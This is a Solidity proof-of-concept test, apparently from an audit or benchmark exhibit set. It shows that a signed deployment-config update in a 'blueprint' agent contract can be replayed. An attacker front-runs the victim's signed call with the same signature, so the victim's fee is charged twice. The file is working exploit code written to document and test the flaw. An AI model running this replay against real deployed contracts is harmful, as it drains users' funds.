// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        address attacker = address(0xBAD);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        uint256 updateCost = 10 ether;

        // Admin configures the payment token and update cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), updateCost);

        // Victim funds and approves the protocol for normal fee payment.
        mockToken.mint(victim, 100 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register balances before any protocol fee transfer.
        _victim(victim);
        _attacker(attacker);
        _protocol(feeWallet);

        uint256 victimStart = mockToken.balanceOf(victim);
        uint256 feeStart = mockToken.balanceOf(feeWallet);

        // Victim creates an agent with token; private worker makes status Pickup.
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId,
            updatedConfig,
            "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        // Attacker front-runs the victim's pending signed update.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            signature
        );

        // Victim's original transaction executes afterward with the same signature.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            signature
        );

        // The same signature was accepted twice, charging the victim twice.
        assertEq(
            mockToken.balanceOf(victim),
            victimStart - 2 * updateCost,
            "victim was not double charged"
        );
        assertEq(
            mockToken.balanceOf(feeWallet),
            feeStart + 2 * updateCost,
            "fee wallet did not receive both payments"
        );
    }
}
